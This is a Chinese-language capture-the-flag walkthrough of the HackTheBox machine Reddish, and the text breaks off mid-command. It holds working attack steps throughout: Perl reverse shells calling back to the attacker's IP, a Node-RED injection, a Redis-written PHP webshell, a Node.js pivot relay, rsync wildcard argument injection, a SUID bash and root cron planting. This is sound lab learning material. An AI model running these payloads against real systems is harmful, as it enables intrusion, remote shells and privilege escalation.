```
---
title: "HTB-Reddish"
date: 2026-12-19T20:00:00+08:00
draft: false
slug: "htb-reddish"
description: "HTB-Reddish 靶机复盘"
categories: ["HTB"]
tags: ["学习笔记"]
---
```

![](asert/Pasted%20image%2020261219104156.png)

# HTB-Reddish



# 1.1 端口扫描

发现只开了一个1800端口
```
┌──(root㉿kali)-[~]
└─# nmap 10.129.4.17 -p 1880 -sCV
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-18 21:34 EST
Nmap scan report for 10.129.4.17
Host is up (0.26s latency).

PORT     STATE SERVICE VERSION
1880/tcp open  http    Node.js Express framework
|_http-title: Error

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 41.54 seconds
```
# 2 Node.js Express framework

```
┌──(root㉿kali)-[~]
└─# curl -X POST 10.129.4.17:1880
{"id":"4f13544b17f787be7f0af27a35fb8d91","ip":"::ffff:10.10.16.2","path":"/red/{id}"} 
```

![](asert/Pasted%20image%2020261219104709.png)

## 2.1 Node-RED RCE

按照提示拼接

```
http://10.129.4.17:1880/red/4f13544b17f787be7f0af27a35fb8d91/#flow/e2b05f12.7df9a
```

![](asert/Pasted%20image%2020261219114512.png)

这台靶机比较老，好像关于Node-RED的比较少

找到一个神秘打法，利用inject模块调整类型为String然后输入payload

```
perl -e 'use Socket;$i="攻击者ip";$p=2333;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

![](asert/Pasted%20image%2020261219120229.png)![](asert/6fda31c7-3fed-49c5-9d7c-dbdf5505caad.png)

再放置一个exec，用线将俩连接起来，然后点击inject左边的蓝框配置好后，点击右上角执行就可以，连上发现就是root权限

# 3 Docker容器

好多命令没有，很奇怪，查看根目录发现是docker

```
# cd /
# ls
bin
boot
dev
etc
home
lib
lib64
media
mnt
node-red
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
# ls -al
total 80
drwxr-xr-x   1 root root 4096 Jul 15  2018 .
drwxr-xr-x   1 root root 4096 Jul 15  2018 ..
-rwxr-xr-x   1 root root    0 May  4  2018 .dockerenv
drwxr-xr-x   1 root root 4096 Jul 15  2018 bin
drwxr-xr-x   2 root root 4096 Jul 15  2018 boot
drwxr-xr-x   5 root root  340 Dec 19 02:19 dev
drwxr-xr-x   1 root root 4096 Jul 15  2018 etc
drwxr-xr-x   1 root root 4096 Jul 15  2018 home
drwxr-xr-x   1 root root 4096 Jul 15  2018 lib
drwxr-xr-x   2 root root 4096 Jul 15  2018 lib64
drwxr-xr-x   2 root root 4096 Jul 15  2018 media
drwxr-xr-x   2 root root 4096 Jul 15  2018 mnt
drwxr-xr-x   1 root root 4096 Dec 19 02:34 node-red
drwxr-xr-x   1 root root 4096 Jul 15  2018 opt
dr-xr-xr-x 176 root root    0 Dec 19 02:19 proc
drwx------   1 root root 4096 Jul 15  2018 root
drwxr-xr-x   3 root root 4096 Jul 15  2018 run
drwxr-xr-x   2 root root 4096 Jul 15  2018 sbin
drwxr-xr-x   2 root root 4096 Jul 15  2018 srv
dr-xr-xr-x  13 root root    0 Dec 19 02:19 sys
drwxrwxrwt   1 root root 4096 Jul 15  2018 tmp
drwxr-xr-x   1 root root 4096 Jul 15  2018 usr
drwxr-xr-x   1 root root 4096 Jul 15  2018 var
# ss -tunlp
Netid  State      Recv-Q Send-Q     Local Address:Port       Peer Address:Port
udp    UNCONN     0      0             127.0.0.11:56281                 *:*
tcp    LISTEN     0      128           127.0.0.11:33033                 *:*
tcp    LISTEN     0      128                   :::1880                 :::*      users:(("node",pid=1,fd=10))
```

![](asert/Pasted%20image%2020261219120229.png)

## 3.1 网络探测

```
# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
13: eth0@if14: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:ac:12:00:02 brd ff:ff:ff:ff:ff:ff
    inet 172.18.0.2/16 brd 172.18.255.255 scope global eth0
       valid_lft forever preferred_lft forever
19: eth1@if20: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:ac:13:00:04 brd ff:ff:ff:ff:ff:ff
    inet 172.19.0.4/16 brd 172.19.255.255 scope global eth1
       valid_lft forever preferred_lft forever
```

## 3.2 代理搭建
用的Stowaway搭建，由于环境命令很少，选择

```
node -e '
const http = require("http");
const fs = require("fs");
const file = fs.createWriteStream("/tmp/agent");
http.get("http://10.10.16.2:8000/linux_x64_agent", (res) => {
  res.pipe(file);
  file.on("finish", () => {
    file.close();
    console.log("下载完成");
  });
}).on("error", (err) => {
  console.error("下载失败:", err.message);
});
'
```
这种形式下载我们的agent到容器中

![](asert/Pasted%20image%2020261219123437.png)

# 3.3 端口扫描及探测

```
┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains nmap -sT -p 22,80,443,3306,6379,8080,8443 172.19.0.2
proxychains nmap -sT -p 22,80,443,3306,6379,8080,8443 172.19.0.3
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-18 23:52 EST
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:80 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:22 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:8080 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:443 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:3306 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:6379  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:8443 <--socket error or timeout!
Nmap scan report for 172.19.0.2
Host is up (0.54s latency).

PORT     STATE  SERVICE
22/tcp   closed ssh
80/tcp   closed http
443/tcp  closed https
3306/tcp closed mysql
6379/tcp open   redis
8080/tcp closed http-proxy
8443/tcp closed https-alt

Nmap done: 1 IP address (1 host up) scanned in 19.29 seconds
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-18 23:52 EST
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:22 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:80  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:443 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:3306 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:8080 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:6379 <--socket error or timeout!
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:8443 <--socket error or timeout!
Nmap scan report for 172.19.0.3
Host is up (0.51s latency).

PORT     STATE  SERVICE
22/tcp   closed ssh
80/tcp   open   http
443/tcp  closed https
3306/tcp closed mysql
6379/tcp closed redis
8080/tcp closed http-proxy
8443/tcp closed https-alt

Nmap done: 1 IP address (1 host up) scanned in 19.05 seconds
```
普通扫有点慢，后面扫出来后针对开放端口又扫一遍，关键结果：
`172.19.0.2:6379 172.19.0.3:80`

先看一下redis

```
┌──(root㉿kali)-[/home/kali/Desktop/Stowaway]
└─# proxychains4 -q redis-cli -h 172.19.0.2
172.19.0.2:6379> info
# Server
redis_version:4.0.9
redis_git_sha1:00000000
redis_git_dirty:0
redis_build_id:cce7cc41d26597f7
redis_mode:standalone
os:Linux 4.15.0-213-generic x86_64
arch_bits:64
multiplexing_api:epoll
atomicvar_api:atomic-builtin
gcc_version:6.4.0
process_id:7
run_id:a3b84c96969439ff4d6539085d381bb68a1164f6
tcp_port:6379
uptime_in_seconds:9490
uptime_in_days:0
hz:10
lru_clock:2494144
executable:/data/redis-server
config_file:

# Clients
connected_clients:1
client_longest_output_list:0
client_biggest_input_buf:0
blocked_clients:0

# Memory
used_memory:849184
used_memory_human:829.28K
used_memory_rss:2289664
used_memory_rss_human:2.18M
used_memory_peak:849184
used_memory_peak_human:829.28K
used_memory_peak_perc:100.11%
used_memory_overhead:836078
used_memory_startup:786448
used_memory_dataset:13106
used_memory_dataset_perc:20.89%
total_system_memory:2090356736
total_system_memory_human:1.95G
used_memory_lua:37888
used_memory_lua_human:37.00K
maxmemory:0
maxmemory_human:0B
maxmemory_policy:noeviction
mem_fragmentation_ratio:2.70
mem_allocator:jemalloc-4.0.3
active_defrag_running:0
lazyfree_pending_objects:0

# Persistence
loading:0
rdb_changes_since_last_save:0
rdb_bgsave_in_progress:0
rdb_last_save_time:1797646766
rdb_last_bgsave_status:ok
rdb_last_bgsave_time_sec:-1
rdb_current_bgsave_time_sec:-1
rdb_last_cow_size:0
aof_enabled:0
aof_rewrite_in_progress:0
aof_rewrite_scheduled:0
aof_last_rewrite_time_sec:-1
aof_current_rewrite_time_sec:-1
aof_last_bgrewrite_status:ok
aof_last_write_status:ok
aof_last_cow_size:0

# Stats
total_connections_received:4
total_commands_processed:2
instantaneous_ops_per_sec:0
total_net_input_bytes:59
total_net_output_bytes:10218
instantaneous_input_kbps:0.00
instantaneous_output_kbps:0.00
rejected_connections:0
sync_full:0
sync_partial_ok:0
sync_partial_err:0
expired_keys:0
expired_stale_perc:0.00
expired_time_cap_reached_count:0
evicted_keys:0
keyspace_hits:0
keyspace_misses:0
pubsub_channels:0
pubsub_patterns:0
latest_fork_usec:0
migrate_cached_sockets:0
slave_expires_tracked_keys:0
active_defrag_hits:0
active_defrag_misses:0
active_defrag_key_hits:0
active_defrag_key_misses:0

# Replication
role:master
connected_slaves:0
master_replid:f4a00ea2e3fd6801fa9d3c36e1059a79807e3148
master_replid2:0000000000000000000000000000000000000000
master_repl_offset:0
second_repl_offset:-1
repl_backlog_active:0
repl_backlog_size:1048576
repl_backlog_first_byte_offset:0
repl_backlog_histlen:0

# CPU
used_cpu_sys:5.57
used_cpu_user:2.43
used_cpu_sys_children:0.00
used_cpu_user_children:0.00

# Cluster
cluster_enabled:0

# Keyspace
172.19.0.2:6379>

```

查看80端口

`view-source:http://172.19.0.3/`
```

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8"/>
        <title>Reddish</title>
        <script src="assets/jquery.js" type="text/javascript"></script>
        <script type="text/javascript">
						$(document).ready(function () {
								incrCounter();
						    getData();
						});

						function getData() {
						    $.ajax({
						        url: "8924d0549008565c554f8128cd11fda4/ajax.php?test=get hits",
						        cache: false,
						        dataType: "text",
						        success: function (data) {
											console.log("Number of hits:", data)
						        },
						        error: function () {
						        }
						    });
						}

						function incrCounter() {
						    $.ajax({
						        url: "8924d0549008565c554f8128cd11fda4/ajax.php?test=incr hits",
						        cache: false,
						        dataType: "text",
						        success: function (data) {
				              console.log("HITS incremented:", data);
						        },
						        error: function () {
						        }
						    });
						}

						/*
							* TODO
							*
							* 1. Share the web folder with the database container (Done)
							* 2. Add here the code to backup databases in /f187a0ec71ce99642e4f0afbd441a68b folder
							* ...Still don't know how to complete it...
						*/
						function backupDatabase() {
								$.ajax({
										url: "8924d0549008565c554f8128cd11fda4/ajax.php?backup=...",
										cache: false,
										dataType: "text",
										success: function (data) {
											console.log("Database saved:", data);
										},
										error: function () {
										}
								});
						}
		</script>
    </head>
    <body><h1>It works!</h1>
    <p>This is the default web page for this server.</p>
    <p>The web server software is running but no content has been added, yet.</p>
    </body>
</html>

```

# 3.4 redis共享目录写shell

页面源码里明确写了：

```
1. Share the web folder with the database container (Done)
2. Add here the code to backup databases in /f187a0ec71ce99642e4f0afbd441a68b folder
```
所以目标路径是：

```
/var/www/html/f187a0ec71ce99642e4f0afbd441a68b/
```

在Redis中输入：

```
172.19.0.2:6379> config set dir /var/www/html/f187a0ec71ce99642e4f0afbd441a68b/
OK
172.19.0.2:6379> config set dbfilename shell.php
OK
172.19.0.2:6379> set x "<?php system($_POST['cmd']); ?>"
OK
(0.75s)
172.19.0.2:6379> save
OK
```

shell写好了，但是好像存活时间不久，过一段时间就会被删除，我反弹shell也发现容器不出网

```
┌──(root㉿kali)-[~]
└─# proxychains redis-cli -h 172.19.0.2 << 'EOF'
config set dir /var/www/html/f187a0ec71ce99642e4f0afbd441a68b/
config set dbfilename shell.php
set x "<?php system($_POST['cmd']); ?>"
save
EOF
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.2:6379  ...  OK
OK
(0.57s)
OK
OK
OK

┌──(root㉿kali)-[~]
└─# # 先确认还在
proxychains curl -I http://172.19.0.3/f187a0ec71ce99642e4f0afbd441a68b/shell.php

# 马上反弹到 Kali
proxychains curl -d "cmd=perl -e 'use Socket;\$i=\"10.10.16.2\";\$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'" http://172.19.0.3/f187a0ec71ce99642e4f0afbd441a68b/shell.php
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:80  ...  OK
HTTP/1.1 200 OK
Date: Sat, 19 Dec 2026 05:16:21 GMT
Server: Apache/2.4.10 (Debian)
X-Powered-By: PHP/7.0.30
Content-Type: text/html; charset=UTF-8

[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.19.0.3:80  ...  OK
Warning: Binary output can mess up your terminal. Use "--output -" to tell curl to
Warning: output it to your terminal anyway, or consider "--output <FILE>" to save to a
Warning: file.
curl: (23) client returned ERROR on write of 113 bytes
```

连接不上，想办法利用Node-RED去将shell反弹到容器，然后再弄到kali上
后面发现依旧不行
# 3.5 通过 Node-RED 容器中转，把 www-data shell 弹回 Kali

上面最后试的是 Perl bind shell：在 www 容器监听 7777，再从 Node-RED 容器连过去。这个思路本身没错，但实际做起来有两个问题：

- Node-RED 容器里没有 `nc`/`ncat`，要连 7777 还得自己用 node/perl 写客户端；
- webshell 执行 bind shell 会一直卡在 `accept`，把 PHP/Apache 的工作进程占住；
- webshell 每 3 分钟还会被删一次
最后换了一个更稳的思路：

www 容器反向连 Node-RED 容器，Node-RED 容器再用 Node.js 做端口转发到 Kali

```
www(172.19.0.3) ---> 172.19.0.4:7778 ---> 10.10.16.2:7778 (Kali)
```

## 3.5.1 为什么不能直接反弹 Kali

www 容器只有 `172.19.0.3` 这个内网地址，没有出网路由，直接 `connect()` 到 Kali 的 `10.10.16.2` 是不通的，前面已经试过
但是 Node-RED 容器 `172.19.0.4` 是双网卡：

- `eth0`：`172.18.0.2`，可以通过宿主机 NAT 访问 Kali；
- `eth1`：`172.19.0.4`，和 www、Redis 在同一个内网
所以可以拿它当跳板

## 3.5.2 在 Node-RED 容器里起 TCP 转发

只有 node 和 perl：
```
$ for x in socat node nodejs python3 python perl nc busybox curl wget bash sh; do printf "%s: " "$x"; command -v $x || echo none; done
socat: none
node: /usr/local/bin/node
nodejs: /usr/local/bin/nodejs
python3: none
python: none
perl: /usr/bin/perl
nc: none
busybox: none
curl: none
wget: none
bash: /bin/bash
sh: /bin/sh
```

所以在 Node-RED 容器的 root shell 里写了一个 Node.js 的转发脚本 `/tmp/relay7778.js`：

```javascript
const net = require('net');
const LISTEN = 7778, TARGET_HOST = '10.10.16.2', TARGET_PORT = 7778;

const server = net.createServer(function(c) {
  console.log(new Date().toISOString() + ' client connected from ' + c.remoteAddress + ':' + c.remotePort);
  const up = net.connect(TARGET_PORT, TARGET_HOST, function() {
    console.log('upstream connected to ' + TARGET_HOST + ':' + TARGET_PORT);
    c.pipe(up);
    up.pipe(c);
  });
  c.on('error', function(e){ console.log('client err ' + e.message); try { up.destroy(); } catch (_) {} });
  up.on('error', function(e){ console.log('upstream err ' + e.message); try { c.destroy(); } catch (_) {} });
  c.on('close', function(){ try { up.destroy(); } catch (_) {} });
  up.on('close', function(){ try { c.destroy(); } catch (_) {} });
});

server.listen(LISTEN, '0.0.0.0', function() {
  console.log('relay listening 0.0.0.0:' + LISTEN + ' -> ' + TARGET_HOST + ':' + TARGET_PORT);
});
```
后台启动：

```
nohup node /tmp/relay7778.js >/tmp/relay7778.log 2>&1 &
echo $! >/tmp/relay7778.pid
cat /tmp/relay7778.log
```
输出：
```
relay listening 0.0.0.0:7778 -> 10.10.16.2:7778
```

## 3.5.3 Kali 起监听

在 Kali 上开 7778 监听：

```
tmux new-session -d -s wwwshell -x 220 -y 50 "nc -lvnp 7778"
tmux attach -t wwwshell
```
后来改成了带循环的监听，断了会自动重新监听：

```
tmux new-session -d -s wwwshell -x 220 -y 50 \
"bash -c 'trap \"\" INT QUIT; while true; do echo LISTENER_READY; nc -lvnp 7778; echo LISTENER_RESTART; sleep 2; done'"
```
另外写了恢复脚本 `/root/wshell.sh`：检查 tmux 和 7778 连接，没有就重新建会话并重新触发 Redis webshell。
## 3.5.4 构造 Perl 反向 shell，base64 + urlencode

因为 www 容器要连的是 Node-RED 容器，所以 Perl payload 的目标 IP 改成 `172.19.0.4`，端口 `7778`：
```
perl -e 'use Socket;$i="172.19.0.4";$p=7778;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
Base64（不加换行）：
```
echo -n 'perl -e '\''use Socket;$i="172.19.0.4";$p=7778;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'\''' | base64 -w0

# 结果
cGVybCAtZSAndXNlIFNvY2tldDskaT0iMTcyLjE5LjAuNCI7JHA9Nzc3ODtzb2NrZXQoUyxQRl9JTkVULFNPQ0tfU1RSRUFNLGdldHByb3RvYnluYW1lKCJ0Y3AiKSk7aWYoY29ubmVjdChTLHNvY2thZGRyX2luKCRwLGluZXRfYXRvbigkaSkpKSl7b3BlbihTVERJTiwiPiZTIik7b3BlbihTVERPVVQsIj4mUyIpO29wZW4oU1RERVJSLCI+JlMiKTtleGVjKCIvYmluL3NoIC1pIik7fTsn
```

## 3.5.5 Redis 重写 webshell 并立刻触发

前面的 `shell.php` 是 `system($_POST['cmd'])`，这次为了方便把 Payload 包成 PHP 代码，改成 `eval` 版本：
```bash
proxychains -q redis-cli -h 172.19.0.2 flushall
proxychains -q redis-cli -h 172.19.0.2 config set dir /var/www/html/f187a0ec71ce99642e4f0afbd441a68b/
proxychains -q redis-cli -h 172.19.0.2 config set dbfilename shell.php
proxychains -q redis-cli -h 172.19.0.2 SET shell '<?php eval($_POST[cmd]); phpinfo(); ?>'
proxychains -q redis-cli -h 172.19.0.2 save
```

这里单引号很重要，不然 `$_POST` 会被当前 shell 展开
因为 webshell 是 `eval($_POST[cmd])`，所以 POST 的 `cmd` 必须是合法的 PHP 代码
```php
system('echo <上面的BASE64> | base64 -d | sh >/dev/null 2>&1 &');
```

实际触发命令：
```bash
proxychains -q curl -s -o /dev/null -w "%{http_code}\n" \
  --data-urlencode "cmd=system('echo cGVybCAtZSAndXNlIFNvY2tldDskaT0iMTcyLjE5LjAuNCI7JHA9Nzc3ODtzb2NrZXQoUyxQRl9JTkVULFNPQ0tfU1RSRUFNLGdldHByb3RvYnluYW1lKCJ0Y3AiKSk7aWYoY29ubmVjdChTLHNvY2thZGRyX2luKCRwLGluZXRfYXRvbigkaSkpKSl7b3BlbihTVERJTiwiPiZTIik7b3BlbihTVERPVVQsIj4mUyIpO29wZW4oU1RERVJSLCI+JlMiKTtleGVjKCIvYmluL3NoIC1pIik7fTsn | base64 -d | sh >/dev/null 2>&1 &');" \
  http://172.19.0.3/f187a0ec71ce99642e4f0afbd441a68b/shell.php
```
几个坑：

1. **为什么要 base64**：Perl 代码里有单引号、双引号、`$`、分号，经过 PHP eval、shell、URL 多层解析很容易被截断或展开，base64 之后只剩字母数字 `+` `/` `=`。
2. **为什么要 urlencode**：Base64 里的 `+` 如果不编码，在表单里会被当成空格；`=`、`&` 也会出问题。用 curl 的 `--data-urlencode` 就自动做了。
3. **为什么末尾要 `>/dev/null 2>&1 &`**：让 Perl 进程在后台挂着 socket 跑，PHP 的 `system()` 立刻返回，不然 Apache/PHP 请求会一直卡住；同时 shell 的输入输出是 Perl 自己 `dup2` 到 socket 的，PHP 返回不影响 shell。
4. **为什么前面有 `phpinfo()`**：原 webshell 自带的，会输出一大段 HTML；而且 Redis 写出来的是 RDB 文件，前面还有 `REDIS0008...` 二进制头，所以 curl 直接把响应输出到终端会提示 `Warning: Binary output can mess up your terminal`，用 `-o /dev/null` 或者保存到文件再 `strings` 看就行。

由于 webshell 每 2~3 分钟会被删，手动先写 shell 再敲命令容易失败，所以写了 `/root/reddish_shell.py`，把“写 webshell + 马上触发”写在一个循环里：

```
for 尝试次数:
    flushall
    config set dir /var/www/html/f187a0ec71ce99642e4f0afbd441a68b/
    config set dbfilename shell.php
    SET shell '<?php eval($_POST[cmd]); phpinfo(); ?>'
    save
    curl --data-urlencode "cmd=system('...');" shell.php -w "%{http_code}"
    如果返回 200 就退出，否则等一秒重试
```

实际执行结果：
```
[*] attempt 1 upload ok=True: flushall => OK | config set dir ... => OK
[*] http=200 resp_len=84119
[*] shell fire result: True
```
Node-RED 容器 relay 日志：

```
relay listening 0.0.0.0:7778 -> 10.10.16.2:7778
client connected from 172.19.0.3:34638
upstream connected to 10.10.16.2:7778
```

Kali 上看到连接：
```
ESTAB 0 0 10.10.16.2:7778 10.129.4.17:58044 users:(("nc",pid=...,fd=4))
```

（因为容器出网会经过宿主机 NAT，所以 Kali 看到的来源是宿主机 `10.129.4.17`，不是 `172.19.0.3`）
```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
$ hostname
www
$ pwd
/var/www/html/f187a0ec71ce99642e4f0afbd441a68b
```

![[Pasted image 20261219145025.png]]

> 备胎思路：如果非要用 bind shell，也可以让 www 容器监听 7777，然后在 Node-RED 容器里用 node 当客户端：
> ```
> node -e "const net=require('net');const c=net.connect(7777,'172.19.0.3');process.stdin.pipe(c);c.pipe(process.stdout);"
> ```
> 但 webshell 那边会一直阻塞在 accept，而且还要自己处理交互，不如上面的 node 转发 + Perl 反连稳定
# 4. www 容器提权（www-data -> root）

## 4.1 信息收集

拿到 www-data shell 后先看用户和定时任务：
```
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

$ ls -la /home/somaro
-r-------- 1 1000 1000 33 user.txt
$ cat /home/somaro/user.txt
cat: /home/somaro/user.txt: Permission denied

$ ls -la /backup
-rw-r--r-- 1 root root 242 May 4 2018 backup.sh

$ cat /backup/backup.sh
cd /var/www/html/f187a0ec71ce99642e4f0afbd441a68b
rsync -a *.rdb rsync://backup:873/src/rdb/
cd / && rm -rf /var/www/html/*
rsync -a rsync://backup:873/src/backup/ /var/www/html/
chown www-data. /var/www/html/f187a0ec71ce99642e4f0afbd441a68b

$ cat /etc/cron.d/backup
*/3 * * * * root sh /backup/backup.sh
```

可以看到`backup.sh` 每 3 分钟执行一次 `rm -rf /var/www/html/*`，然后从 backup 重新同步回来；这个 cron 是 **root** 执行的，而且 `cd` 到了我们可写的 `/var/www/html/f187a0ec71ce99642e4f0afbd441a68b/`
就是用这个去提权的

## 4.2 利用 rsync 通配符做参数注入
可以参考一下这个
https://gtfobins.org/gtfobins/rsync/
`backup.sh` 里这条命令
```
rsync -a *.rdb rsync://backup:873/src/rdb/
```
`*.rdb` 是 shell 通配符，目录里有什么 `.rdb` 文件就会展开成什么参数
-e 在 rsync 里的含义是“指定远程 shell 程序
所以去构造两个文件：
`shell.rdb`：root 要执行的脚本；
`-e sh shell.rdb`：一个文件名里带空格、以 `-e` 开头的空文件，shell 会把目录里所有以 .rdb 结尾的文件名，直接展开成命令参数
```
-e sh shell.rdb    shell.rdb
```
第一个参数是**一个文件名**，但 rsync 的参数解析会把开头的 `-e` 当成 `--rsh` 选项，选项值是后面的 `sh shell.rdb`。rsync 在建立远程连接时会用这个 rsh 命令，也就是以 root 执行：
```
sh shell.rdb
```
简单来说就是用一个名字叫 -e sh shell.rdb 的文件，把“文件名”伪装成 rsync 的 -e 选项，骗 root 的 rsync 去执行 shell.rdb
## 4.3 具体操作

先写 payload，输出都放到 `/tmp`，因为 web 目录执行完马上会被 `rm -rf` 删掉
```
cat > /tmp/shell.sh <<'EOF'
#!/bin/sh
cp /home/somaro/user.txt /tmp/user_flag.txt
chmod 644 /tmp/user_flag.txt
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
```
实际我放进去的版本后面还加了一段 `setsid perl ... bind 5555` 的 bind shell 备用，但这次没用到，核心就是上面几行：复制 user.txt 到 /tmp 并复制一个 SUID bash

放进 web 目录：
```
cd /var/www/html/f187a0ec71ce99642e4f0afbd441a68b
cp /tmp/shell.sh ./shell.rdb
printf '' > './-e sh shell.rdb'
```

```
$ ls -lab
-rw-r--r-- ... -e sh shell.rdb
-rw-r--r-- ... shell.rdb

$ find . -maxdepth 1 -name '*.rdb' -printf '<%f>\n'
<-e sh shell.rdb>
<shell.rdb>
```
> 踩坑：直接在 tmux 里粘贴很长的 base64 命令到 `nc` 的终端时，有一次被终端/输入法搞坏成 `lecho ...` 和乱码，导致 `shell.rdb` 是 0 字节。后来改成通过 PHP webshell 的 `file_put_contents()` + `base64_decode()` 写文件：
> php
> file_put_contents('/tmp/shell.sh', base64_decode('...'));
> file_put_contents('/var/www/html/f187a0ec71ce99642e4f0afbd441a68b/shell.rdb', base64_decode('...'));
> file_put_contents('/var/www/html/f187a0ec71ce99642e4f0afbd441a68b/-e sh shell.rdb', '');
> 这样文件内容和文件名都不会被终端搞坏。交互 shell 里写的话，每条命令尽量短一点，或者用 heredoc

等下一次 `*/3` 的 cron 触发
```
$ date
Sat Dec 19 06:59:12 UTC 2026
# 等到 07:00:00 之后
$ ls -la /tmp/rootbash /tmp/user_flag.txt
-rwsr-xr-x 1 root root 1029624 Dec 19 07:00 /tmp/rootbash
-rw-r--r-- 1 root root      33 Dec 19 07:00 /tmp/user_flag.txt
```

`/tmp/rootbash` 已经变成 `-rwsr-xr-x root root`，这时候执行
```
$ /tmp/rootbash -p -c 'id; cat /home/somaro/user.txt'
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
cb81758970349ad06e381cda96378cf2
```

`-p` 必须加，否则 bash 会主动丢弃 SUID 权限。到这里 `user.txt` 拿到了
![[Pasted image 20261219154403.png]]

# 5. backup 容器写 cron，拿 root.txt

root.txt 不在 www 容器里，它在宿主机的根分区 /dev/sda2 上，而能接触宿主磁盘的是 backup 容器
www 容器里的 root 不能直接看 backup 容器的文件系统，也不能随便看宿主磁盘
所以我们需要在 backup 容器里也能执行命令，而且是 root 身份

## 5.1 利用 rsync 写 backup 容器定时任务
这里的 rsync 服务：

```
rsync://backup:873/src/...
```

模块 `src` 对应的就是 backup 容器的根目录，所以可以写：
`rsync://backup:873/src/etc/cron.d/` → backup 容器的 `/etc/cron.d/`
`rsync://backup:873/src/tmp/` → backup 容器的 `/tmp/`

我这里没有再去弹 backup 容器的交互 shell，而是让 cron 直接把 `root.txt` 复制到 backup 的 `/tmp/rootflag.txt`，再从 www 用 rsync 拉回来，效果一样而且更省事

先写两个文件（当前是 www-data，文件最终要给 root cron 用，所以属主必须是 root）：
```
# /tmp/priv
* * * * * root /bin/bash /tmp/priv.sh
```

```
# /tmp/priv.sh
#!/bin/bash
cat /mnt2/root/root.txt > /tmp/rootflag.txt 2>/tmp/cat2err.txt
chmod 644 /tmp/rootflag.txt /tmp/cat2err.txt
ls -la /mnt2/root > /tmp/lsroot2.txt 2>&1
chmod 644 /tmp/lsroot2.txt
cat /mnt2/home/somaro/user.txt > /tmp/userflag2.txt 2>/dev/null
chmod 644 /tmp/userflag2.txt 2>/dev/null
```

因为之前已经用 `/tmp/rootbash` 提权，可以直接用 root 身份写、改属主并上传：
```
echo '* * * * * root /bin/bash /tmp/priv.sh' \
